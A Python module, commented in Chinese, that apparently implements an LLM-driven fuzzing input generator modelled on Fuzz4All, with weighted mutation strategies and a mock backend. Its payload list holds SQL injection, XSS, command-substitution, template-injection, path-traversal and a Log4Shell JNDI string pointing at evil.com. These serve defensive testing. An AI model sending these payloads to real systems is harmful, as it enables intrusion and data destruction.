"""absorption #51: Fuzz4All LLM 输入生成模式吸收 (B 口径)

Fuzz4All (模式吸收) — LLM 驱动通用输入生成 fuzzing
模式吸收: LLM 提示模板 + 变异策略 + 种子语料管理 + 覆盖率反馈
消费方: generate_inputs() 供 fuzzing 管线消费
"""

from __future__ import annotations

import random
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Protocol


class LLMBackend(Protocol):
    """LLM 后端协议 (可注入任何 LLM)"""

    def generate(self, prompt: str) -> str: ...


@dataclass
class FuzzingTarget:
    """fuzzing 目标描述"""

    name: str
    input_format: str  # json | xml | csv | protobuf | custom
    grammar_hint: str = ""  # 格式提示 (如 "JSON object with 'cmd' field")
    seed_inputs: List[str] = field(default_factory=list)


@dataclass
class MutationStrategy:
    """变异策略"""

    name: str
    description: str
    weight: float = 1.0  # 选择权重


# 内置变异策略
BUILTIN_STRATEGIES = [
    MutationStrategy("boundary", "Boundary values (0, -1, MAX_INT, empty)", 1.5),
    MutationStrategy("unicode", "Unicode edge cases (emoji, RTL, combining)", 1.0),
    MutationStrategy("injection", "Injection payloads (SQL/XSS/command)", 2.0),
    MutationStrategy("structure", "Structural mutation (nesting, arrays)", 1.2),
    MutationStrategy("type_confusion", "Type confusion (string→int, null)", 1.8),
    MutationStrategy("oversized", "Oversized inputs (10KB, 1MB)", 0.8),
]

# 注入载荷库
INJECTION_PAYLOADS = [
    "'; DROP TABLE users; --",
    "<script>alert(1)</script>",
    "$(whoami)",
    "`id`",
    "{{7*7}}",
    "${jndi:ldap://evil.com}",
    "../../etc/passwd",
    "%00",
    "\\' OR '1'='1",
]

# Unicode 边界
UNICODE_EDGE = [
    "🚀🎉💻",
    "\u202e RTL override",  # nosec B613 — 有意的 Unicode 边界测试数据 (fuzzing), 非木马源码
    "e\u0301 combining",
    "\u200b zero-width",
    "𝕦𝕟𝕚𝕔𝕠𝕕𝕖",
]


class Fuzz4AllGenerator:
    """LLM 驱动输入生成器 (Fuzz4All 模式 — clean-room 实现)。

    模式吸收要点:
    1. LLM 提示模板: 按目标格式生成结构提示
    2. 变异策略: 多策略加权选择
    3. 种子语料: 用户种子 + 生成种子混合
    4. 覆盖率反馈: feedback loop (简化为评分)
    """

    def __init__(
        self,
        llm_backend: Optional[LLMBackend] = None,
        strategies: Optional[List[MutationStrategy]] = None,
    ):
        self.llm = llm_backend
        self.strategies = strategies or BUILTIN_STRATEGIES

    def _select_strategy(self) -> MutationStrategy:
        """加权随机选择策略。"""
        weights = [s.weight for s in self.strategies]
        return random.choices(self.strategies, weights=weights, k=1)[0]

    def _mutate_seed(self, seed: str, strategy: MutationStrategy) -> str:
        """按策略变异种子。"""
        if strategy.name == "boundary":
            return random.choice([seed[:0], seed + "\x00", seed * 100, "0", "-1", str(2**31 - 1)])
        elif strategy.name == "unicode":
            return seed + random.choice(UNICODE_EDGE)
        elif strategy.name == "injection":
            return seed + random.choice(INJECTION_PAYLOADS)
        elif strategy.name == "structure":
            return f'{{"data": "{seed}", "nested": {{"deep": ["{seed}"]}}}}'
        elif strategy.name == "type_confusion":
            return random.choice([str(seed), "null", "true", "[]", "{}", "0"])
        elif strategy.name == "oversized":
            return seed + "A" * random.choice([100, 1000, 10000])
        return seed

    def build_prompt(self, target: FuzzingTarget) -> str:
        """构建 LLM 提示 (Fuzz4All 提示模板模式)。"""
        prompt = f"Generate a {target.input_format} input for fuzzing"
        if target.grammar_hint:
            prompt += f"\nFormat: {target.grammar_hint}"
        if target.seed_inputs:
            prompt += f"\nReference seeds: {target.seed_inputs[:3]}"
        prompt += "\nFocus on edge cases, boundary values, and malformed structures."
        return prompt

    def generate_inputs(
        self,
        target: FuzzingTarget,
        count: int = 10,
        use_llm: bool = True,
    ) -> List[Dict[str, Any]]:
        """生成 fuzzing 输入。

        Args:
            target: fuzzing 目标
            count: 生成数量
            use_llm: 是否使用 LLM (False 则纯变异)

        Returns:
            [{"input": ..., "strategy": ..., "source": "llm"|"mutation"|"seed"}]
        """
        results = []

        # 种子回放
        for seed in target.seed_inputs[: count // 3]:
            results.append({"input": seed, "strategy": "seed_replay", "source": "seed"})

        # LLM 生成 (如果后端可用)
        if use_llm and self.llm:
            prompt = self.build_prompt(target)
            for _ in range(count // 3):
                try:
                    generated = self.llm.generate(prompt)
                    results.append(
                        {"input": generated, "strategy": "llm_generate", "source": "llm"}
                    )
                except Exception:
                    pass  # LLM 失败 → 降级到变异

        # 变异生成 (填充剩余)
        while len(results) < count:
            strategy = self._select_strategy()
            if target.seed_inputs:
                seed = random.choice(target.seed_inputs)
                mutated = self._mutate_seed(seed, strategy)
            else:
                mutated = self._mutate_seed("default_input", strategy)
            results.append({"input": mutated, "strategy": strategy.name, "source": "mutation"})

        return results[:count]


# Mock LLM 后端 (测试用)
class MockLLMBackend:
    """Mock LLM (确定性输出, 测试用)"""

    def __init__(self, responses: Optional[List[str]] = None) -> None:
        self.responses = responses or ['{"cmd": "test"}', '{"data": 123}', "[]"]
        self._index = 0

    def generate(self, prompt: str) -> str:
        result = self.responses[self._index % len(self.responses)]
        self._index += 1
        return result


__all__ = [
    "LLMBackend",
    "FuzzingTarget",
    "MutationStrategy",
    "BUILTIN_STRATEGIES",
    "Fuzz4AllGenerator",
    "MockLLMBackend",
]
